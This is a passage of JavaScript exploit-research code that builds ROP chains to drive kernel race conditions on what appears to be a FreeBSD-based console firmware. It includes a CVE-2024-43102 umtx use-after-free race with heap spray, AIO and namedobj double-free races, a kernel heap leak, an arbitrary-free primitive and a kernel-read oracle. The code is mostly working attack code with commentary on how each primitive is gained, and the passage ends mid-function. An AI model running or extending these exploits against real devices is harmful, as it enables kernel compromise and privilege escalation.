  // Primary target: a load gadget `mov rax,[rdi]; ret` = 48 8b 07 c3, which
  // would let a chain copy a runtime value (an id, an fd, a mutex address)
  // from memory into a register, unlocking real object races.
  //
  // Dump: hits, first address, libkernel base, and a status code:
  //   0 = scan ran, 0xbad = scan failed (message in the buffer)
  gadget_scan: function (A) {
    var out = A.malloc(0x40);
    A.zero(out, 0x40);
    var T = native_context.targets;
    try {
      var libk = T.syscall_wrapper - 0x1c500 - 7;  // 14.00 impl.lk_close
      var data = read_memory(libk, 0x1000, 'GSCAN');
      var hits = 0;
      var first = 0;
      var i;
      for (i = 0; i + 4 <= data.length; i++) {
        if (data[i] === 0x48 && data[i + 1] === 0x8b && data[i + 2] === 0x07 && data[i + 3] === 0xc3) {
          hits++;
          if (first === 0) first = libk + i;
        }
      }
      A.write64(out, hits);
      A.write64(out + 8, first);
      A.write64(out + 16, libk);
      A.write64(out + 24, data.length);
    } catch (e) {
      A.write64(out, 0xbad);
      A.write_string(out + 8, String((e && e.message) || e).slice(0, 40));
    }
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(20, []));            // getpid keeps the chain valid
    A.meta.probe_count = 1;
    A.meta.probe_bufs = { scan: { ptr: out, size: 0x30 } };
  },

  // ---------------------------------------------------------------
  // CVE-2024-43102 RACE: concurrent UMTX_SHM_DESTROY x2 + LOOKUP.
  //
  // Public writeup (accessvector.net, FreeBSD-SA-24:14.umtx): two threads
  // destroying the same SHM handle underflow ushm_refcnt, so a third thread's
  // LOOKUP can attach a freed shmfd to a fresh fd. Detection from the writeup:
  // spray the freed 0x100 bucket with 0x41, then fcntl(fd, F_GET_SEALS) reads
  // shm_seals: 0x41414141 means the fd really points at reclaimed memory.
  //
  // Three thr_new children synchronize on a futex barrier in a shared page:
  //   A: DESTROY(key)   B: DESTROY(key)   C: LOOKUP(key)
  // then each stores its syscall return in a marker and spins.
  // Parent: map shared page, CREAT(key), close(fd), start A/B/C, park 0.5s,
  // WAKE all, park 2s, spray, fcntl(fd, F_GET_SEALS), park 1s.
  //
  // Dump: a, b, c returns and seals. Hit = a==0 && b==0 && c>0 and
  // seals==0x41414141.
  //
  // spec: { "fd": <deterministic shm fd>, "park": <s> }
  thr_new_shm_destroy_race: function (A) {
    var s = A.spec || {};
    var SHARED = 0x32000000;
    var KEY = SHARED + 0x100;
    var BARRIER = SHARED;
    var T = native_context.targets;
    var target_fd = (s.fd !== undefined) ? s.fd : 5;
    var ts = A.malloc(16);
    A.zero(ts, 16);
    A.write64(ts, (s.park !== undefined) ? s.park : 2);
    A.write64(ts + 8, 0);
    var tsh = A.malloc(16);
    A.zero(tsh, 16);
    A.write64(tsh, 0);
    A.write64(tsh + 8, 500000000);       // 0.5 s
    var tsw = A.malloc(16);
    A.zero(tsw, 16);
    A.write64(tsw, 5);                   // waiter timeout 5 s
    A.write64(tsw + 8, 0);
    var spray = A.malloc(0x100);
    for (var sp = 0; sp < 0x100; sp += 8) A.write64(spray + sp, 0x4141414141414141n);
    var mks = {};
    var build_child = function(name, op) {
      var STACK = 0x1000;
      var stack = A.malloc(STACK);
      A.zero(stack, STACK);
      var L = stack + STACK - 0xc0;
      for (var j = 0; j < STACK; j += 8) A.write64(stack + j, L);
      var marker = A.malloc(8);
      A.write64(marker, 0xdeadbeef);
      var q = 0;
      var em = function(v) { A.write64(L + q, v); q += 8; };
      em(T.pop_rax); em(454);            // barrier WAIT
      em(T.pop_rdi); em(BARRIER);
      em(T.pop_rsi); em(2);              // UMTX_OP_WAIT
      em(T.pop_rdx); em(0);              // expected futex value
      em(T.pop_rcx); em(0);
      em(T.pop_r8); em(tsw);             // timeout
      em(T.syscall_wrapper);
      em(T.pop_rax); em(454);            // race op
      em(T.pop_rdi); em(0);
      em(T.pop_rsi); em(25);             // UMTX_OP_SHM
      em(T.pop_rdx); em(op);             // CREAT/LOOKUP/DESTROY
      em(T.pop_rcx); em(KEY);            // key = uaddr1
      em(T.pop_r8); em(0);
      em(T.syscall_wrapper);
      em(T.pop_rdi); em(marker);
      em(T.store_rax);
      em(T.pop_rsp); em(L + q - 8);      // spin on the pop_rsp we just wrote
      var param = A.malloc(0x68);
      A.zero(param, 0x68);
      A.write64(param, T.pop_rsp);
      A.write64(param + 16, stack);
      A.write64(param + 24, STACK);
      var ctid = A.malloc(8);
      A.zero(ctid, 8);
      A.write64(param + 48, ctid);
      mks[name] = marker;
      return param;
    };
    var pA = build_child('a', 3);        // DESTROY
    var pB = build_child('b', 3);        // DESTROY
    var pC = build_child('c', 2);        // LOOKUP
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(477, [SHARED, 0x10000, 3, 0x1001, -1, 0]));  // shared page
    A.push(A.syscall(454, [0, 25, 1, KEY, 0]));                   // CREAT
    A.push(A.syscall(6, [target_fd]));                            // close(fd)
    A.push(A.syscall(455, [pA, 0x68]));
    A.push(A.syscall(455, [pB, 0x68]));
    A.push(A.syscall(455, [pC, 0x68]));
    A.push(A.syscall(240, [tsh, 0]));                             // let them wait
    A.push(A.syscall(454, [BARRIER, 3, 3, 0, 0]));                // WAKE all
    A.push(A.syscall(240, [ts, 0]));                              // let race run
    A.push(A.syscall(0x36, [-1, 0x40D00000, spray]));             // ioctl spray
    A.push(A.syscall(92, [target_fd, 1038, 0]));                  // fcntl F_GET_SEALS
    A.push(A.syscall(240, [ts, 0]));
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
    A.meta.probe_bufs = {
      a: { ptr: mks['a'], size: 8 },
      b: { ptr: mks['b'], size: 8 },
      c: { ptr: mks['c'], size: 8 }
    };
  },

  // ---------------------------------------------------------------
  // namedobj concurrent DELETE race.
  //
  // In a fresh process the first namedobj_create returns id 159 (proven by
  // P20). Deleting the same id twice returns success twice (P20 del1=0,
  // del2=0). This runs the two deletes CONCURRENTLY:
  //   parent: create(159), thr_new child, park 0.5s, WAKE, delete(159)
  //   child:  WAIT(barrier), delete(159), store return, spin
  // If the delete path looks the object up before either side frees it, both
  // frees hit the same 0x18 object + 0x20 name buffer => double free. The
  // child's stored return is dumped; a kernel panic is the positive signal.
  //
  // spec: { "id": <namedobj id>, "park": <s> }
  thr_new_namedobj_race: function (A) {
    var s = A.spec || {};
    // Barrier word in stage memory: thr_new children share the address
    // space, so a fixed 0x32000000 mapping is unnecessary (and a hazard if
    // that VA is occupied on a given boot).
    var SHARED = A.malloc(8);
    A.write64(SHARED, 0);
    var id = (s.id !== undefined) ? s.id : 159;
    var T = native_context.targets;
    var ts = A.malloc(16);
    A.zero(ts, 16);
    A.write64(ts, 1);
    A.write64(ts + 8, 0);
    var tsh = A.malloc(16);
    A.zero(tsh, 16);
    A.write64(tsh, 0);
    A.write64(tsh + 8, 500000000);     // 0.5 s
    var tsw = A.malloc(16);
    A.zero(tsw, 16);
    A.write64(tsw, 5);
    A.write64(tsw + 8, 0);
    var name = A.malloc(32);
    A.write_string(name, 'raceobj');
    var STACK = 0x2000;
    var stack = A.malloc(STACK);
    A.zero(stack, STACK);
    var L = stack + STACK - 0x200;
    for (var j = 0; j < STACK; j += 8) A.write64(stack + j, L);
    var marker = A.malloc(8);
    A.write64(marker, 0xdeadbeef);
    A.write64(L, T.pop_rax);
    A.write64(L + 8, 454);              // barrier WAIT
    A.write64(L + 16, T.pop_rdi);
    A.write64(L + 24, SHARED);
    A.write64(L + 32, T.pop_rsi);
    A.write64(L + 40, 2);               // UMTX_OP_WAIT
    A.write64(L + 48, T.pop_rdx);
    A.write64(L + 56, 0);               // expected
    A.write64(L + 64, T.pop_r8);
    A.write64(L + 72, tsw);             // timeout
    A.write64(L + 80, T.syscall_wrapper);
    A.write64(L + 88, T.pop_rax);
    A.write64(L + 96, 558);             // namedobj_delete
    A.write64(L + 104, T.pop_rdi);
    A.write64(L + 112, id);
    A.write64(L + 120, T.syscall_wrapper);
    A.write64(L + 128, T.pop_rdi);
    A.write64(L + 136, marker);
    A.write64(L + 144, T.store_rax);    // marker = child delete return
    A.write64(L + 152, T.pop_rsp);
    A.write64(L + 160, L + 152);        // spin
    var param = A.malloc(0x68);
    A.zero(param, 0x68);
    A.write64(param, T.pop_rsp);
    A.write64(param + 16, stack);
    A.write64(param + 24, STACK);
    var ctid = A.malloc(8);
    A.zero(ctid, 8);
    A.write64(param + 48, ctid);
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(557, [name, 0x4141414141414141n, 0]));       // create -> 159
    A.push(A.syscall(455, [param, 0x68]));                       // child waits
    A.push(A.syscall(240, [tsh, 0]));                            // let it block
    A.push(A.syscall(454, [SHARED, 3, 1, 0, 0]));                // WAKE child
    A.push(A.syscall(558, [id, 0, 0]));                          // parent delete
    A.push(A.syscall(240, [ts, 0]));                             // settle
    A.push(A.syscall(557, [name, 0x4242424242424242n, 0]));       // re-create
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
    A.meta.probe_bufs = { child_ret: { ptr: marker, size: 8 }, tid: { ptr: ctid, size: 8 } };
  },

  // ---------------------------------------------------------------
  // cpuset_setaffinity reachability (488). The corpus's AIO double-free is
  // real but could not be reclaimed because the two frees land in different
  // per-CPU UMA caches and cpuset_setaffinity was EPERM on 14.10. If pinning
  // works on 14.00, the reclaim becomes tractable.
  // Dump: set return, get return, and the returned mask.
  cpuset_probe: function (A) {
    var mask = A.malloc(8);
    A.write64(mask, 1);                 // CPU 0
    var got = A.malloc(8);
    A.write64(got, 0);
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(488, [1, 3, -1, 8, mask]));  // CPU_LEVEL_WHICH, CPU_WHICH_TID, -1
    A.push(A.syscall(487, [1, 3, -1, 8, got]));   // getaffinity
    A.meta.probe_count = 2;
    A.meta.probe_bufs = { mask_got: { ptr: got, size: 8 } };
  },

  // ---------------------------------------------------------------
  // AIO double-free reproduction (corpus STATE.md 2026-11-29 recipe).
  //
  // 669(count=2, class=3) publishes a group with two queue entries and
  // copies their ids into IDBUF. After a 200 ms park both the child and the
  // parent call 662 on the SAME first id (the id buffer is the argument, so
  // no runtime value has to be loaded). The second delete hits the
  // rem_ids != 1 path and frees the same 0x58 entry again. Then 8 more
  // submits spray the zone.
  //
  // Dump: ids[0..1], child delete return, parent delete return, spray ids.
  // A kernel panic is a positive signal; surviving with both deletes 0 means
  // the double-free happened and reclaim is the next problem.
  //
  // spec: { "park": <ms park as fraction of s> }
  thr_new_aio_doublefree: function (A) {
    var s = A.spec || {};
    var T = native_context.targets;
    var stage = (s.stage !== undefined) ? s.stage : 'race';
    var triple = (stage === 'triple');
    var nids = triple ? 3 : 2;
    var IDBUF = A.malloc(0x40);
    A.zero(IDBUF, 0x40);
    var DATA = A.malloc(0x40);
    A.zero(DATA, 0x40);
    var REQS = A.malloc(0x28 * 4);
    A.zero(REQS, 0x28 * 4);
    var k;
    for (k = 0; k < nids; k++) {
      A.write64(REQS + k * 0x28 + 0x00, 0);      // offset
      A.write64(REQS + k * 0x28 + 0x08, 0x10);   // byte count
      A.write64(REQS + k * 0x28 + 0x10, DATA);   // data ptr
      A.write64(REQS + k * 0x28 + 0x18, 0);      // result ptr
      A.write32(REQS + k * 0x28 + 0x20, 1);      // fd
    }
    var ts2 = A.malloc(16);
    A.zero(ts2, 16);
    A.write64(ts2, 0);
    A.write64(ts2 + 8, 200000000);               // 200 ms
    var tsw = A.malloc(16);
    A.zero(tsw, 16);
    A.write64(tsw, 5);
    A.write64(tsw + 8, 0);
    var RES = A.malloc(0x40);
    A.zero(RES, 0x40);
    var RESC = A.malloc(0x40);
    A.zero(RESC, 0x40);
    var nkids = triple ? 3 : ((stage === 'two_kids') ? 2 : 1);
    var params = [];
    var markers = [];
    for (k = 0; k < nkids; k++) {
      params.push((function (kk) {
        var STACK = 0x1000;
        var stack = A.malloc(STACK);
        A.zero(stack, STACK);
        var L = stack + STACK - 0x90;
        for (var j = 0; j < STACK; j += 8) A.write64(stack + j, L);
        var marker = A.malloc(8);
        A.write64(marker, 0xdeadbeef);
        markers.push(marker);
        var q = 0;
        var em = function (v) { A.write64(L + q, v); q += 8; };
        em(T.pop_rax); em(454);                 // barrier WAIT
        em(T.pop_rdi); em(0x32000000);
        em(T.pop_rsi); em(2);
        em(T.pop_rdx); em(0);
        em(T.pop_r8); em(tsw);
        em(T.syscall_wrapper);
        em(T.pop_rax); em(662);                 // aio_multi_delete
        em(T.pop_rdi); em(IDBUF + (triple ? kk * 4 : 0));
        em(T.pop_rsi); em(1);
        em(T.pop_rdx); em(RESC);
        em(T.syscall_wrapper);
        em(T.pop_rdi); em(marker);
        em(T.store_rax);
        em(T.pop_rsp); em(L + q - 8);
        var param = A.malloc(0x68);
        A.zero(param, 0x68);
        A.write64(param, T.pop_rsp);
        A.write64(param + 16, stack);
        A.write64(param + 24, STACK);
        var ctid = A.malloc(8);
        A.zero(ctid, 8);
        A.write64(param + 48, ctid);
        return param;
      })(k));
    }
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(477, [0x32000000, 0x10000, 3, 0x1001, -1, 0])); // barrier page
    A.push(A.syscall(670, [0, 0, 0, 0, 0, 0]));                      // aio_init
    A.push(A.syscall(669, [0x1001, REQS, nids, 3, IDBUF]));          // submit
    if (stage !== 'submit') {
      A.push(A.syscall(240, [ts2, 0]));                              // park 200 ms
      if (stage === 'one_delete') {
        A.push(A.syscall(662, [IDBUF, 1, RES]));                     // single delete
      } else {
        for (k = 0; k < params.length; k++) A.push(A.syscall(455, [params[k], 0x68]));
        A.push(A.syscall(454, [0x32000000, 3, params.length, 0, 0])); // WAKE all
        if (stage === 'race') A.push(A.syscall(662, [IDBUF, 1, RES]));
        A.push(A.syscall(240, [ts2, 0]));                            // settle
      }
    }
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
    var bufs = {
      idbuf: { ptr: IDBUF, size: 0x10 },
      resp: { ptr: RES, size: 0x10 },
      resc: { ptr: RESC, size: 0x10 }
    };
    for (k = 0; k < markers.length; k++) bufs['mk' + k] = { ptr: markers[k], size: 8 };
    A.meta.probe_bufs = bufs;
  },

  // ---------------------------------------------------------------
  // AIO entry-UAF: 662-delete vs the completion worker on the same
  // 0x58 entry (the non-lock-closed path from the refcount trace).
  //
  // Stage measure: submit a BLOCKED read on a socketpair end, park
  // 100 ms, then 662-delete the id while the entry is still pending.
  // Dump: socketpair fds (SV), the id buffer, and the delete return.
  //   resc=0x10 (EBUSY) => 662 refuses pending entries, the race needs
  //   the completion window (feed first, then delete).
  //   resc=0 => the entry was freed while the worker still owns it.
  // ---------------------------------------------------------------
  thr_new_aio_entry_uaf: function (A) {
    var s = A.spec || {};
    var T = native_context.targets;
    var stage = (s.stage !== undefined) ? s.stage : 'measure';
    var rounds = s.rounds || 32;
    var IDBUF = A.malloc(0x40); A.zero(IDBUF, 0x40);
    var DATA = A.malloc(0x100); A.zero(DATA, 0x100);
    var REQS = A.malloc(0x28); A.zero(REQS, 0x28);
    var RES = A.malloc(0x40); A.zero(RES, 0x40);
    var RESC = A.malloc(0x200);
    for (var rz = 0; rz < 0x200; rz += 8) A.write64(RESC + rz, 0xdeadbeef);
    var SV = A.malloc(16); A.zero(SV, 16);
    var ts = A.malloc(16); A.zero(ts, 16);
    A.write64(ts, 0);
    A.write64(ts + 8, 100000000); // 100 ms
    // AIO read request: 16 bytes from fd 8 (first socketpair pair is
    // 5/8 - SV in the dump settles it).
    var rfd = (s.rfd !== undefined) ? s.rfd : 8;
    A.write64(REQS + 0x00, 0);       // offset
    A.write64(REQS + 0x08, 0x10);    // byte count
    A.write64(REQS + 0x10, DATA);    // data ptr
    A.write64(REQS + 0x18, 0);       // result ptr
    A.write32(REQS + 0x20, rfd);     // fd
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(670, [0, 0, 0, 0, 0, 0]));        // aio_init
    A.push(A.syscall(135, [1, 1, 0, SV]));             // socketpair
    if (stage === 'measure') {
      A.push(A.syscall(669, [0x1001, REQS, 1, 3, IDBUF])); // submit blocked read
      A.push(A.syscall(240, [ts, 0]));                   // park 100 ms
      A.push(A.syscall(662, [IDBUF, 1, RESC]));          // delete while pending
    } else if (stage === 'watch') {
      // Sample aio_error() right after the read is fed. The sequence of
      // PROBE_CALL returns shows when the entry leaves the pending state,
      // i.e. where a delete stops being refused with EBUSY.
      A.push(A.syscall(669, [0x1001, REQS, 1, 3, IDBUF])); // submit blocked read
      A.push(A.syscall(4, [5, DATA, 1]));                  // feed -> completion
      var nw = s.samples || 24;
      for (var w = 0; w < nw; w++) {
        A.push(A.syscall(664, [IDBUF]));                   // aio_error
      }
    } else if (stage === 'race') {
      // Timing sweep: feed the socketpair to complete the read, delay for
      // r % gaps dummy syscalls, then delete. resc[r] records the result;
      // any 0 means the delete ran while the worker was still completing
      // the entry (the double-free window).
      for (var r = 0; r < rounds; r++) {
        A.push(A.syscall(669, [0x1001, REQS, 1, 3, IDBUF])); // blocked read
        A.push(A.syscall(4, [5, DATA, 1]));                  // feed 1 byte
        for (var g = 0; g < (r % 8); g++) A.push(A.syscall(20, [])); // getpid delay
        A.push(A.syscall(662, [IDBUF, 1, RESC + r * 4]));    // delete
      }
    } else if (stage === 'race2') {
      // Two-thread race: N barrier-synced children each 662-delete the id
      // while the parent feeds the socketpair (completing the read). The
      // children's delete returns land in markers/resc, one slot each.
      var tsw = A.malloc(16); A.zero(tsw, 16);
      A.write64(tsw, 5);                                  // 5 s barrier timeout
      A.write64(tsw + 8, 0);
      // Children park in a blocking sleep. A tight pop_rsp loop starves
      // the process and the page never gets to dump.
      var lts = A.malloc(16); A.zero(lts, 16);
      A.write64(lts, 60);                                 // 60 s park
      var bts = A.malloc(16); A.zero(bts, 16);
      A.write64(bts + 8, 500000000);                      // 0.5 s
      var kids = s.kids || 8;
      var markers = [];
      var params = [];
      for (var kk = 0; kk < kids; kk++) {
        var STACK = 0x1000;
        var stack = A.malloc(STACK);
        A.zero(stack, STACK);
        var L = stack + STACK - 0x200;
        for (var j = 0; j < STACK; j += 8) A.write64(stack + j, L);
        var marker = A.malloc(8);
        A.write64(marker, 0xdeadbeef);
        markers.push(marker);
        // Per-child stagger: child kk deletes kk ms after the wake, so one
        // of them lands while the completion worker is releasing the entry.
        var dts = A.malloc(16);
        A.zero(dts, 16);
        A.write64(dts + 8, kk * 1000000);
        var q = 0;
        var em = function (v) { A.write64(L + q, v); q += 8; };
        em(T.pop_rax); em(454);                // barrier WAIT
        em(T.pop_rdi); em(0x32000000);
        em(T.pop_rsi); em(2);
        em(T.pop_rdx); em(0);
        em(T.pop_r8); em(tsw);
        em(T.syscall_wrapper);
        if (s.nodelete) {
          em(T.pop_rax); em(20);                 // getpid control
          em(T.syscall_wrapper);
        } else {
          em(T.pop_rax); em(240);                // stagger sleep
          em(T.pop_rdi); em(dts);
          em(T.pop_rsi); em(0);
          em(T.syscall_wrapper);
          em(T.pop_rax); em(662);                // aio_multi_delete
          em(T.pop_rdi); em(IDBUF);
          em(T.pop_rsi); em(1);
          em(T.pop_rdx); em(RESC + kk * 0x10);
          em(T.syscall_wrapper);
        }
        em(T.pop_rdi); em(marker);
        em(T.store_rax);
        // Park in a blocking sleep; a spin loop starves the process.
        var park = q;
        em(T.pop_rax); em(240);                // nanosleep
        em(T.pop_rdi); em(lts);
        em(T.pop_rsi); em(0);
        em(T.syscall_wrapper);
        em(T.pop_rsp); em(L + park);
        var param = A.malloc(0x68);
        A.zero(param, 0x68);
        A.write64(param, T.pop_rsp);
        A.write64(param + 16, stack);
        A.write64(param + 24, STACK);
        var ctid = A.malloc(8);
        A.zero(ctid, 8);
        A.write64(param + 48, ctid);
        params.push(param);
      }
      A.push(A.syscall(477, [0x32000000, 0x10000, 3, 0x1001, -1, 0])); // barrier page
      A.push(A.syscall(669, [0x1001, REQS, 1, 3, IDBUF]));  // blocked read
      for (var k2 = 0; k2 < params.length; k2++) A.push(A.syscall(455, [params[k2], 0x68]));
      A.push(A.syscall(240, [bts, 0]));                     // let children block in WAIT
      A.push(A.syscall(454, [0x32000000, 3, params.length, 0, 0])); // WAKE all
      if (!s.nofeed) A.push(A.syscall(4, [5, DATA, 1]));   // parent feeds
      A.push(A.syscall(240, [bts, 0]));                     // let worker + child finish
      A.meta.probe_bufs_extra = markers;
    }
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
    var pb = {
      idbuf: { ptr: IDBUF, size: 0x10 },
      resc: { ptr: RESC, size: (stage === 'measure') ? 0x10 : rounds * 4 },
      sv: { ptr: SV, size: 8 }
    };
    for (var mk = 0; mk < markers.length; mk++) {
      pb['m' + mk] = { ptr: markers[mk], size: 8 };
    }
    A.meta.probe_bufs = pb;
  },

  // ---------------------------------------------------------------
  // Does IPMI connect(0x400) block in conn_wait? (single decisive test)
  //
  // The H4/H5 exploitation plans all hinge on the connecting thread
  // sleeping inside conn_wait. Earlier single-threaded evidence said
  // connect returns -1 immediately, but conn_wait's decompilation clearly
  // sleeps with a timeout, and the check is state-dependent. With real
  // thr_new children we can simply observe it:
  //   parent: create_client(cid), thr_new(child: connect(0x400, cid)),
  //           park 2 s
  //   child:  connect, store return, spin
  // Dump: cid, connect return. 0xdeadbeef = still blocked after 2 s.
  thr_new_ipmi_connect_block: function (A) {
    var T = native_context.targets;
    var name = A.malloc(0x40);
    A.zero(name, 0x40);
    A.write_string(name, 'aggr_ipmi');
    var cid = A.malloc(0x40);
    A.zero(cid, 0x40);
    var cout = A.malloc(0x40);
    A.zero(cout, 0x40);
    var ts = A.malloc(16);
    A.zero(ts, 16);
    A.write64(ts, 2);
    A.write64(ts + 8, 0);
    var fake = A.malloc(0x1000);
    A.zero(fake, 0x1000);
    var marker = A.malloc(8);
    A.write64(marker, 0xdeadbeef);
    var STACK = 0x1000;
    var stack = A.malloc(STACK);
    A.zero(stack, STACK);
    var L = stack + STACK - 0x80;
    for (var j = 0; j < STACK; j += 8) A.write64(stack + j, L);
    A.write64(L, T.pop_rax);
    A.write64(L + 8, 622);
    A.write64(L + 16, T.pop_rdi);
    A.write64(L + 24, 0x400);          // connect
    A.write64(L + 32, T.pop_rsi);
    A.write64(L + 40, cid);            // client id block
    A.write64(L + 48, T.pop_rdx);
    A.write64(L + 56, 0x40);
    A.write64(L + 64, T.pop_rcx);
    A.write64(L + 72, cout);
    A.write64(L + 80, T.pop_r8);
    A.write64(L + 88, 0x40);
    A.write64(L + 96, T.syscall_wrapper);
    A.write64(L + 104, T.pop_rdi);
    A.write64(L + 112, marker);
    A.write64(L + 120, T.store_rax);
    A.write64(L + 128, T.pop_rsp);
    A.write64(L + 136, L + 128);
    var param = A.malloc(0x68);
    A.zero(param, 0x68);
    A.write64(param, T.pop_rsp);
    A.write64(param + 16, stack);
    A.write64(param + 24, STACK);
    A.write64(param + 32, fake);       // tls_base so failing paths don't kill the child
    A.write64(param + 40, 0x1000);
    var ctid = A.malloc(8);
    A.zero(ctid, 8);
    A.write64(param + 48, ctid);
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(622, [2, name, 0x40, cid, 0x40, 0])); // create_client
    A.push(A.syscall(455, [param, 0x68]));                 // child connects
    A.push(A.syscall(240, [ts, 0]));                       // park 2 s
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
    A.meta.probe_bufs = {
      cid: { ptr: cid, size: 0x10 },
      conn_ret: { ptr: marker, size: 8 },
      cout: { ptr: cout, size: 0x10 },
      tid: { ptr: ctid, size: 8 }
    };
  },

  // ---------------------------------------------------------------
  // mdbg_service(601) cmd 0x10: uninitialized 0x1000 kernel heap leak.
  //
  // Recovered code (sys_601_deep asm at 0xca0d6c):
  //   buf = malloc(0x1000); copyout(arg1, buf, 0x1000); free(buf);
  // The copyout happens before any zeroing, and there is no credential
  // check on this command. arg1 is our stage buffer, so the kernel hands us
  // 0x1000 bytes of whatever was in that heap page.
  //
  // The dump is limited to 0x40 bytes per PROBE_BUF, so the same buffer is
  // registered 16 times at 0x40-byte offsets (first 0x400 bytes).
  mdbg_leak_601: function (A) {
    var buf = A.malloc(0x1000);
    for (var i = 0; i < 0x1000; i += 8) A.write64(buf + i, 0xaaaaaaaaaaaaaaaan);
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(601, [0x10, buf, 0]));
    A.meta.probe_count = 1;
    var bufs = {};
    for (var c = 0; c < 16; c++) bufs['l' + c] = { ptr: buf + c * 0x40, size: 0x40 };
    A.meta.probe_bufs = bufs;
  },

  // ---------------------------------------------------------------
  // mdbg arbitrary-free proof. 601(cmd 0x12) writes two user qwords to
  // td+0x578/+0x580 (recovered asm 0xca0e5c); teardown kfree's them at
  // process exit. Plant a deliberately invalid pointer, then exit(0):
  //   console panics  => the write + kfree really executed (primitive proven)
  //   clean exit      => either the command was gated or no teardown ran
  // spec: { "ptr": <hex string>, "ptr2": <hex string> }
  mdbg_free_test: function (A) {
    var s = A.spec || {};
    var p1 = BigInt(s.ptr || '0x4141414141414141');
    var p2 = BigInt(s.ptr2 || '0x4242424242424242');
    var hdr = A.malloc(0x20);
    A.write64(hdr, p1);
    A.write64(hdr + 8, p2);
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(601, [0x12, 0, hdr]));
    A.push(A.syscall(1, [0]));          // exit -> teardown
    A.meta.probe_count = 2;
    A.meta.probe_bufs = { hdr: { ptr: hdr, size: 0x20 } };
  },

  // ---------------------------------------------------------------
  // Does trace_ctrl(734) use td+0x578 as its context?
  // 601 cmd 0x11 mallocs 0x480, copies our data in, and stores it at
  // td+0x578 (recovered asm 0xca0e03..0xca0e78; arg1 must be 0, arg2 points
  // to a 0x18 header {val, buf_ptr, ?}). Then 734 runs in the same chain.
  // The SIGSTOP raised by 0x11 is delivered only on return to userland, so
  // 734 executes first. Signal: console DOWN = 734 still hit a NULL context;
  // console UP (no dump) = 734 consumed our buffer instead.
  mdbg_trace_ctx: function (A) {
    var hdr = A.malloc(0x20);
    A.zero(hdr, 0x20);
    var ub = A.malloc(0x480);
    for (var i = 0; i < 0x480; i += 8) A.write64(ub + i, 0x4141414141414141n);
    A.write64(hdr, 0);            // header value
    A.write64(hdr + 8, ub);       // buffer pointer
    A.write64(hdr + 16, 0);
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(601, [0x11, 0, hdr]));
    A.push(A.syscall(734, [0, 0, 0, 0, 0, 0]));
    A.meta.probe_count = 2;
    A.meta.probe_bufs = { hdr: { ptr: hdr, size: 0x18 }, ub0: { ptr: ub, size: 0x40 } };
  },

  // ---------------------------------------------------------------
  // Aim trace_ctrl(734) via 601 cmd 0x12 (no SIGSTOP on this path).
  // 0x12 copies 0x20 user bytes: [0] -> td+0x578, [8] -> td+0x580, then
  // returns normally (asm 0xca0e5c..0xca158e). 734 then runs in the same
  // chain. If 734 dereferences td+0x578, the NULL panic disappears and the
  // pivot returns a dump; we point it at a controlled 0x480 stage buffer.
  mdbg_trace_ctx12: function (A) {
    var hdr = A.malloc(0x20);
    A.zero(hdr, 0x20);
    var fake = A.malloc(0x480);
    A.zero(fake, 0x480);        // zeroed: any lock field reads as unlocked, and
                               // kernel writes into it show up in the dump
    A.write64(hdr, fake);        // -> td+0x578
    A.write64(hdr + 8, fake + 8); // -> td+0x580
    A.write64(hdr + 16, 0);
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(601, [0x12, 0, hdr]));
    A.push(A.syscall(734, [0, 0, 0, 0, 0, 0]));
    A.meta.probe_count = 2;
    A.meta.probe_bufs = { hdr: { ptr: hdr, size: 0x18 }, fake0: { ptr: fake, size: 0x40 } };
  },

  // ---------------------------------------------------------------
  // Blind kernel-read oracle via 597 + 601 cmd 0x12.
  // 601(0x12) writes td+0x578; 597 then reads *(u32*)(td+0x578+0x128) and
  // branches. Two children (own td => own one-shot bit) aim at two fake
  // contexts whose +0x128 differ (0 vs 0x2000000). If 597's return differs
  // between them, the comparison on kernel memory is observable => a 1-bit
  // kernel read primitive for any address (set +0x578 = addr-0x128).
  oracle597: function (A) {
    var T = native_context.targets;
    var ts = A.malloc(16);
    A.zero(ts, 16);
    A.write64(ts, 1);
    A.write64(ts + 8, 0);
    var f1 = A.malloc(0x200);
    A.zero(f1, 0x200);
    A.write32(f1 + 0x128, 0);
    var f2 = A.malloc(0x200);
    A.zero(f2, 0x200);
    A.write32(f2 + 0x128, 0x2000000);
    var hdr = function (target) {
      var h = A.malloc(0x20);
      A.zero(h, 0x20);
      A.write64(h, target);   // -> td+0x578
      A.write64(h + 8, 0);    // -> td+0x580 (0 so teardown does not free)
      return h;
    };
    var h1 = hdr(f1);
    var h2 = hdr(f2);
    var fake = A.malloc(0x1000);
    A.zero(fake, 0x1000);
    var mk1 = A.malloc(8);
    A.write64(mk1, 0xdeadbeef);
    var mk2 = A.malloc(8);
    A.write64(mk2, 0xdeadbeef);
    var child = function (h, marker) {
      var STACK = 0x1000;
      var stack = A.malloc(STACK);
      A.zero(stack, STACK);
      var L = stack + STACK - 0x90;
      for (var j = 0; j < STACK; j += 8) A.write64(stack + j, L);
      var q = 0;
      var em = function (v) { A.write64(L + q, v); q += 8; };
      em(T.pop_rax); em(601);
      em(T.pop_rdi); em(0x12);
      em(T.pop_rsi); em(0);
      em(T.pop_rdx); em(h);
      em(T.syscall_wrapper);
      em(T.pop_rax); em(597);
      em(T.pop_rdi); em(0);
      em(T.pop_rsi); em(0);
      em(T.pop_rdx); em(0);
      em(T.pop_rcx); em(0);
      em(T.pop_r8); em(0);
      em(T.syscall_wrapper);
      em(T.pop_rdi); em(marker);
      em(T.store_rax);
      em(T.pop_rsp); em(L + q - 8);
      var param = A.malloc(0x68);
      A.zero(param, 0x68);
      A.write64(param, T.pop_rsp);
      A.write64(param + 16, stack);
      A.write64(param + 24, STACK);
      A.write64(param + 32, fake);
